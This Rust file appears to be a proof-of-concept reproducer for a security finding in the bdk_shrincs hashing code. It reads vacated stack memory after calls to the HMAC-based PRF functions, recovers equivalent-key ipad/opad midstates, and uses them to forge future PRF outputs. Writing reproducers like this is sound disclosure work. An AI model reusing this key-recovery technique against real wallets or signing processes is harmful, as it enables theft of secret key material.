//! Paired-control stack-residue & equivalent-key midstate recovery reproducer
//! for bdk_shrincs `hmac_sha256`, `prf_msg_sl`, and `prf_msg_sf`
//! (`crates/shrincs/src/hash.rs` L214-275)
//! at shrincsnet/bdk-dev commit 88a2202a87c4cce92db474c5c0c4997ada2d4cab.

use std::hint::black_box;
use std::mem::MaybeUninit;

use bdk_shrincs::internals::{prf_msg_sf, prf_msg_sl, Node};
use bitcoin_hashes::{sha256, Hash, HashEngine};

const POISON_WINDOW: usize = 16384;
const SCAN_WINDOW: usize = 8192;

#[inline(never)]
fn poison_stack() {
    let mut buf = [0xAAu8; POISON_WINDOW];
    black_box(&mut buf);
}

/// Copies vacated stack bytes into a caller-supplied heap buffer without
/// allocating inside this frame (so allocator frames do not disturb residue).
#[inline(never)]
fn snapshot_stack(dst: &mut [u8; SCAN_WINDOW]) {
    let buf: MaybeUninit<[u8; SCAN_WINDOW]> = MaybeUninit::uninit();
    // SAFETY: Forensic inspection of this thread's own vacated stack frame bytes
    // immediately after the target call returns; black_box prevents UB elision.
    let raw: &[u8] = unsafe {
        core::slice::from_raw_parts(black_box(buf.as_ptr() as *const u8), SCAN_WINDOW)
    };
    dst.copy_from_slice(raw);
    black_box(dst);
}

#[inline(never)]
fn noop_control(sk_prf: &Node, extra: &Node, msg: &[u8]) -> Node {
    let _ = black_box((sk_prf, extra, msg));
    [0u8; 16]
}

#[inline(never)]
fn call_prf_msg_sl(sk_prf: &Node, opt_rand: &Node, msg: &[u8]) -> Node {
    let parts: [&[u8]; 1] = [black_box(msg)];
    black_box(prf_msg_sl(black_box(sk_prf), black_box(opt_rand), black_box(&parts)))
}

#[inline(never)]
fn call_prf_msg_sf(
    sk_prf: &Node,
    pk_seed: &Node,
    leaf_height: u8,
    leaf_index: u64,
    msg: &[u8],
) -> Node {
    let parts: [&[u8]; 1] = [black_box(msg)];
    black_box(prf_msg_sf(
        black_box(sk_prf),
        black_box(pk_seed),
        black_box(leaf_height),
        black_box(leaf_index),
        black_box(&parts),
    ))
}

fn to_ne_u32_words(be_bytes: &[u8]) -> Vec<u8> {
    let mut out = Vec::with_capacity(be_bytes.len());
    for chunk in be_bytes.chunks_exact(4) {
        let w = u32::from_be_bytes([chunk[0], chunk[1], chunk[2], chunk[3]]);
        out.extend_from_slice(&w.to_ne_bytes());
    }
    out
}

fn ne_words_to_be_32(ne_bytes: &[u8]) -> [u8; 32] {
    let mut be = [0u8; 32];
    for (i, chunk) in ne_bytes.chunks_exact(4).enumerate() {
        let w = u32::from_ne_bytes([chunk[0], chunk[1], chunk[2], chunk[3]]);
        be[4 * i..4 * i + 4].copy_from_slice(&w.to_be_bytes());
    }
    be
}

fn hmac_from_midstates(ipad_be: [u8; 32], opad_be: [u8; 32], parts: &[&[u8]]) -> Node {
    let mut ei = sha256::HashEngine::from_midstate(sha256::Midstate::from_byte_array(ipad_be), 64);
    for p in parts {
        ei.input(p);
    }
    let inner = sha256::Hash::from_engine(ei);
    let mut eo = sha256::HashEngine::from_midstate(sha256::Midstate::from_byte_array(opad_be), 64);
    eo.input(inner.as_byte_array());
    let full = sha256::Hash::from_engine(eo).to_byte_array();
    let mut r = [0u8; 16];
    r.copy_from_slice(&full[..16]);
    r
}

struct Targets {
    expected_r: Node,
    patterns: Vec<(&'static str, Vec<u8>)>,
}

fn build_hmac_targets(padded_key: &[u8; 64], parts: &[&[u8]]) -> Targets {
    let mut ipad = [0x36u8; 64];
    let mut opad = [0x5cu8; 64];
    for i in 0..64 {
        ipad[i] ^= padded_key[i];
        opad[i] ^= padded_key[i];
    }

    let mut ei = sha256::Hash::engine();
    ei.input(&ipad);
    let ipad_midstate_be = ei.midstate().to_byte_array();
    for p in parts {
        ei.input(p);
    }
    let inner = sha256::Hash::from_engine(ei).to_byte_array();

    let mut eo = sha256::Hash::engine();
    eo.input(&opad);
    let opad_midstate_be = eo.midstate().to_byte_array();
    eo.input(&inner);
    let full_out = sha256::Hash::from_engine(eo).to_byte_array();

    let mut r = [0u8; 16];
    r.copy_from_slice(&full_out[..16]);

    let patterns = vec![
        ("raw_sk_prf_16B", padded_key[..16].to_vec()),
        ("ipad_key_prefix_16B_be", ipad[..16].to_vec()),
        ("opad_key_prefix_16B_be", opad[..16].to_vec()),
        ("ipad_midstate_32B_u32ne", to_ne_u32_words(&ipad_midstate_be)),
        ("opad_midstate_32B_u32ne", to_ne_u32_words(&opad_midstate_be)),
        ("inner_digest_32B_be", inner.to_vec()),
        ("inner_digest_32B_u32ne", to_ne_u32_words(&inner)),
        ("truncated_out_tail_16B_be", full_out[16..32].to_vec()),
        ("truncated_out_tail_16B_u32ne", to_ne_u32_words(&full_out[16..32])),
        ("full_out_32B_be", full_out.to_vec()),
    ];
    Targets { expected_r: r, patterns }
}

fn find_offsets(haystack: &[u8], needle: &[u8]) -> Vec<usize> {
    haystack
        .windows(needle.len())
        .enumerate()
        .filter_map(|(i, w)| if w == needle { Some(i) } else { None })
        .collect()
}

fn run_case(
    label: &str,
    targets: &Targets,
    control: impl FnOnce() -> Node,
    target: impl FnOnce() -> Node,
    future_check: impl FnOnce([u8; 32], [u8; 32]) -> (Node, Node),
) -> String {
    let mut ctrl_stack = Box::new([0u8; SCAN_WINDOW]);
    let mut tgt_stack = Box::new([0u8; SCAN_WINDOW]);

    poison_stack();
    let _ = black_box(control());
    snapshot_stack(&mut ctrl_stack);

    poison_stack();
    let got_r = black_box(target());
    snapshot_stack(&mut tgt_stack);

    assert_eq!(got_r, targets.expected_r, "{label}: output mismatch");

    let mut entries = Vec::new();
    let mut ipad_off = None;
    let mut opad_off = None;
    for (name, pat) in &targets.patterns {
        let c = find_offsets(&ctrl_stack[..], pat);
        let t = find_offsets(&tgt_stack[..], pat);
        assert_eq!(c.len(), 0, "{label}: paired control must have 0 hits for {name}");
        if *name == "ipad_midstate_32B_u32ne" && !t.is_empty() {
            ipad_off = Some(t[0]);
        }
        if *name == "opad_midstate_32B_u32ne" && !t.is_empty() {
            opad_off = Some(t[0]);
        }
        entries.push(format!(
            "\"{}\": {{\"control_hits\": {}, \"target_hits\": {}}}",
            name,
            c.len(),
            t.len()
        ));
    }

    let eq_key_recovered = if let (Some(io), Some(oo)) = (ipad_off, opad_off) {
        let rec_ipad = ne_words_to_be_32(&tgt_stack[io..io + 32]);
        let rec_opad = ne_words_to_be_32(&tgt_stack[oo..oo + 32]);
        let (forged, actual) = future_check(rec_ipad, rec_opad);
        assert_eq!(forged, actual, "{label}: equivalent-key future PRF mismatch");
        true
    } else {
        false
    };

    format!(
        "{{\"case\": \"{}\", \"equivalent_key_future_prf_matched\": {}, \"hits\": {{{}}}}}",
        label,
        eq_key_recovered,
        entries.join(", ")
    )
}

fn main() {
    let profile = if cfg!(debug_assertions) { "debug" } else { "release" };

    let sk_prf: Node = [
        0x13, 0x37, 0x42, 0x99, 0xab, 0xcd, 0xef, 0x01,
        0x23, 0x45, 0x67, 0x89, 0xde, 0xad, 0xbe, 0xef,
    ];
    let opt_rand: Node = [
        0xfe, 0xdc, 0xba, 0x98, 0x76, 0x54, 0x32, 0x10,
        0x0f, 0x1e, 0x2d, 0x3c, 0x4b, 0x5a, 0x69, 0x78,
    ];
    let opt_rand_future: Node = [0x99; 16];
    let pk_seed: Node = [
        0x55, 0x66, 0x77, 0x88, 0x99, 0xaa, 0xbb, 0xcc,
        0xdd, 0xee, 0xff, 0x11, 0x22, 0x33, 0x44, 0x00,
    ];
    let msg_short = b"hello";
    let msg_long = [0x42u8; 80];
    let msg_future = b"brand-new unseen future transaction sighash";

    let mut sl_key = [0u8; 64];
    sl_key[..16].copy_from_slice(&sk_prf);
    let mut sf_key = [0xFFu8; 64];
    sf_key[..16].copy_from_slice(&sk_prf);

    let leaf_height: u8 = 250;
    let leaf_index: u64 = 7;
    let mut leaf = [0u8; 9];
    leaf[0] = leaf_height;
    leaf[1..].copy_from_slice(&leaf_index.to_be_bytes());

    let c1 = run_case(
        "prf_msg_sl_short_5B",
        &build_hmac_targets(&sl_key, &[&opt_rand[..], &msg_short[..]]),
        || noop_control(&sk_prf, &opt_rand, msg_short),
        || call_prf_msg_sl(&sk_prf, &opt_rand, msg_short),
        |ipad_be, opad_be| {
            (
                hmac_from_midstates(ipad_be, opad_be, &[&opt_rand_future[..], &msg_future[..]]),
                prf_msg_sl(&sk_prf, &opt_rand_future, &[&msg_future[..]]),
            )
        },
    );
    let c2 = run_case(
        "prf_msg_sf_short_5B",
        &build_hmac_targets(&sf_key, &[&pk_seed[..], &leaf[..], &msg_short[..]]),
        || noop_control(&sk_prf, &pk_seed, msg_short),
        || call_prf_msg_sf(&sk_prf, &pk_seed, leaf_height, leaf_index, msg_short),
        |ipad_be, opad_be| {
            let mut leaf2 = [0u8; 9];
            leaf2[0] = 249;
            leaf2[1..].copy_from_slice(&42u64.to_be_bytes());
            (
                hmac_from_midstates(ipad_be, opad_be, &[&pk_seed[..], &leaf2[..], &msg_future[..]]),
                prf_msg_sf(&sk_prf, &pk_seed, 249, 42, &[&msg_future[..]]),
            )
        },
    );
    let c3 = run_case(
        "prf_msg_sl_multiblock_80B",
        &build_hmac_targets(&sl_key, &[&opt_rand[..], &msg_long[..]]),
        || noop_control(&sk_prf, &opt_rand, &msg_long),
        || call_prf_msg_sl(&sk_prf, &opt_rand, &msg_long),
        |ipad_be, opad_be| {
            (
                hmac_from_midstates(ipad_be, opad_be, &[&opt_rand_future[..], &msg_future[..]]),
                prf_msg_sl(&sk_prf, &opt_rand_future, &[&msg_future[..]]),
            )
        },
    );
    let c4 = run_case(
        "prf_msg_sf_multiblock_80B",
        &build_hmac_targets(&sf_key, &[&pk_seed[..], &leaf[..], &msg_long[..]]),
        || noop_control(&sk_prf, &pk_seed, &msg_long),
        || call_prf_msg_sf(&sk_prf, &pk_seed, leaf_height, leaf_index, &msg_long),
        |ipad_be, opad_be| {
            let mut leaf2 = [0u8; 9];
            leaf2[0] = 249;
            leaf2[1..].copy_from_slice(&42u64.to_be_bytes());
            (
                hmac_from_midstates(ipad_be, opad_be, &[&pk_seed[..], &leaf2[..], &msg_future[..]]),
                prf_msg_sf(&sk_prf, &pk_seed, 249, 42, &[&msg_future[..]]),
            )
        },
    );

    println!("{{\"profile\": \"{}\", \"cases\": [{}, {}, {}, {}]}}", profile, c1, c2, c3, c4);
}
